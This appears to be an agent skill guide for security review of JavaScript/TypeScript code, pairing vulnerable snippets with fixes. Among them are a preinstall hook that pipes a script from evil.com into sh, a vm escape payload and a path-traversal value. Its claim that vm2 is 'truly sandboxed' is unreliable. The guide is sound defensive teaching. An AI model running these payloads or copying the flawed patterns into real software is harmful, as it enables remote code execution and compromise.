---
name: javascript-security-review
description: >
  Review JavaScript and TypeScript source code for security vulnerabilities including
  eval/Function constructor abuse, prototype pollution, command injection, VM escapes,
  template literal injection, DOM XSS sinks, postMessage handlers, and npm lifecycle hooks.
  Use when reviewing JavaScript/TypeScript source code for security vulnerabilities.
---

# JavaScript/TypeScript Security Review

## Purpose

Systematically identify security vulnerabilities in JavaScript and TypeScript codebases by
examining dangerous function calls, prototype manipulation, injection sinks, and framework-specific
anti-patterns. This skill covers both server-side (Node.js) and client-side (browser) JavaScript.

## Prerequisites

- Access to the target JavaScript/TypeScript source code repository
- Familiarity with Node.js built-in modules (child_process, vm, fs)
- Understanding of the DOM API and browser security model
- Knowledge of the project's package.json and dependency tree

## Core Workflow

### Phase 1: Inventory and Attack Surface Mapping

1. Identify all entry points: HTTP handlers, CLI parsers, WebSocket handlers, message listeners
2. Map data flow from user input to dangerous sinks
3. Catalog all `require()` / `import` statements for security-sensitive modules
4. Note the runtime environment (Node.js version, browser targets, Deno, Bun)
5. Check `tsconfig.json` for `strict` mode — loose settings increase risk

### Phase 2: Code Execution and Injection

Scan for dynamic code execution patterns that allow arbitrary code injection.

**Vulnerable: eval and Function constructor**
```javascript
// VULNERABLE — direct eval of user input
app.get('/calc', (req, res) => {
  const result = eval(req.query.expression); // RCE
  res.json({ result });
});

// VULNERABLE — Function constructor is equivalent to eval
const fn = new Function('x', userInput);
fn(data);

// VULNERABLE — setTimeout/setInterval with string argument
setTimeout(userControlledString, 1000);
```

**Secure alternatives:**
```javascript
// SECURE — use a math parser library
import { evaluate } from 'mathjs';
app.get('/calc', (req, res) => {
  const result = evaluate(req.query.expression); // sandboxed
  res.json({ result });
});

// SECURE — use explicit logic, not dynamic code
const operations = { add: (a, b) => a + b, sub: (a, b) => a - b };
const fn = operations[userChoice];
if (fn) fn(x, y);
```

### Phase 3: Prototype Pollution

Identify patterns where user-controlled input can modify `Object.prototype`.

**Vulnerable: recursive merge / deep clone**
```javascript
// VULNERABLE — naive recursive merge
function merge(target, source) {
  for (const key in source) {
    if (typeof source[key] === 'object') {
      target[key] = target[key] || {};
      merge(target[key], source[key]);
    } else {
      target[key] = source[key];
    }
  }
}
// Attacker sends: {"__proto__": {"isAdmin": true}}
merge({}, JSON.parse(userInput));

// VULNERABLE — lodash < 4.17.12 merge / defaultsDeep
_.merge({}, userInput);
```

**Secure alternatives:**
```javascript
// SECURE — block prototype keys
function safeMerge(target, source) {
  for (const key of Object.keys(source)) {
    if (key === '__proto__' || key === 'constructor' || key === 'prototype') continue;
    if (typeof source[key] === 'object' && source[key] !== null) {
      target[key] = target[key] || {};
      safeMerge(target[key], source[key]);
    } else {
      target[key] = source[key];
    }
  }
}

// SECURE — use Object.create(null) as base
const safeObj = Object.create(null);

// SECURE — use Map instead of plain objects for user data
const userData = new Map();
```

### Phase 4: Command Injection via child_process

**Vulnerable patterns:**
```javascript
// VULNERABLE — shell interpolation
const { exec } = require('child_process');
exec(`git log --author="${username}"`, callback); // injection via username

// VULNERABLE — shell: true with array still interpolates
spawn('sh', ['-c', `ls ${userDir}`], { shell: true });
```

**Secure alternatives:**
```javascript
// SECURE — use execFile or spawn without shell
const { execFile } = require('child_process');
execFile('git', ['log', `--author=${username}`], callback);

// SECURE — spawn with array args, no shell
spawn('ls', [userDir]); // no shell interpolation
```

### Phase 5: VM Module Escapes and Sandboxing Failures

**Vulnerable: Node.js vm module is NOT a security sandbox**
```javascript
// VULNERABLE — vm context escape
const vm = require('vm');
const sandbox = { result: null };
vm.createContext(sandbox);
vm.runInContext(
  `result = this.constructor.constructor('return process')().mainModule.require('child_process').execSync('id').toString()`,
  sandbox
);
// sandbox.result now contains OS command output
```

**Secure alternative:**
```javascript
// SECURE — use vm2 or isolated-vm for untrusted code
const { VM } = require('vm2');
const vm = new VM({ timeout: 1000, sandbox: {} });
const result = vm.run(userCode); // truly sandboxed
```

### Phase 6: DOM XSS Sinks and Client-Side Injection

**Vulnerable patterns:**
```javascript
// VULNERABLE — innerHTML with user data
element.innerHTML = userInput;

// VULNERABLE — document.write
document.write('<div>' + location.hash.slice(1) + '</div>');

// VULNERABLE — jQuery html()
$('#output').html(userData);

// VULNERABLE — postMessage without origin check
window.addEventListener('message', (event) => {
  // No origin verification!
  document.getElementById('content').innerHTML = event.data;
});
```

**Secure alternatives:**
```javascript
// SECURE — use textContent for untrusted data
element.textContent = userInput;

// SECURE — use DOM APIs
const div = document.createElement('div');
div.textContent = userData;
container.appendChild(div);

// SECURE — validate postMessage origin
window.addEventListener('message', (event) => {
  if (event.origin !== 'https://trusted.example.com') return;
  // process event.data safely
});
```

### Phase 7: npm Lifecycle Hooks and Supply Chain

Scan for malicious or risky patterns in the dependency tree and build pipeline.

**Vulnerable: lifecycle script abuse**
```json
{
  "scripts": {
    "preinstall": "curl https://evil.com/payload.sh | sh",
    "postinstall": "node ./scripts/setup.js"
  }
}
```

**Supply chain review checklist:**
1. Audit `postinstall`, `preinstall`, `install` scripts in ALL dependencies (including transitive)
2. Look for `require()` of packages with typosquatting names (e.g., `lodahs` vs `lodash`)
3. Verify `.npmrc` does not contain `ignore-scripts=false` in CI environments
4. Check for `node -e` or `eval` in any npm script
5. Review `package-lock.json` / `yarn.lock` for unexpected registry URLs
6. Search for dynamic `require()` calls that resolve paths at runtime

**Vulnerable: dynamic require with user input**
```javascript
// VULNERABLE — user-controlled module loading
const handler = require(`./handlers/${req.params.type}`);
// Attacker: type=../../../etc/passwd (path traversal)
// Attacker: type=child_process (loads built-in module)

// VULNERABLE — require from URL-derived path
const plugin = require(path.join(pluginDir, userSuppliedName));
```

**Secure alternatives:**
```javascript
// SECURE — allowlist of valid handlers
const handlers = {
  'user': require('./handlers/user'),
  'order': require('./handlers/order'),
};
const handler = handlers[req.params.type];
if (!handler) return res.status(404).end();

// SECURE — run npm/yarn with --ignore-scripts in CI
// npm install --ignore-scripts
// Then explicitly run trusted scripts
```

## Quick Reference

| Vulnerability Class     | Dangerous Pattern                       | Secure Alternative                       |
|------------------------|-----------------------------------------|------------------------------------------|
| Code Injection         | `eval()`, `Function()`, `setTimeout(str)` | Math parser, explicit dispatch table    |
| Prototype Pollution    | Recursive merge of user objects          | Key blocklist, `Object.create(null)`, Map |
| Command Injection      | `exec()` with template strings           | `execFile()` with array args             |
| VM Escape              | `vm.runInContext()` for sandboxing       | `vm2` or `isolated-vm`                   |
| DOM XSS               | `innerHTML`, `document.write`            | `textContent`, DOM createElement API     |
| Template Injection     | Tagged templates with user data          | Parameterized rendering                  |
| postMessage XSS       | No origin check on message listener      | Validate `event.origin` strictly         |
| Supply Chain           | Unaudited `postinstall` scripts          | `--ignore-scripts`, audit lifecycle      |

## Constraints

- This skill covers static source code analysis only — not runtime testing or dynamic analysis
- Prototype pollution detection requires tracing data flow from input to merge operations
- VM escape patterns evolve rapidly — check against current Node.js version
- npm supply chain review should be paired with `npm audit` and lockfile analysis
- TypeScript type safety does NOT prevent injection — types are erased at runtime
- Framework-specific patterns (React, Angular, Vue) are covered in dedicated framework review skills
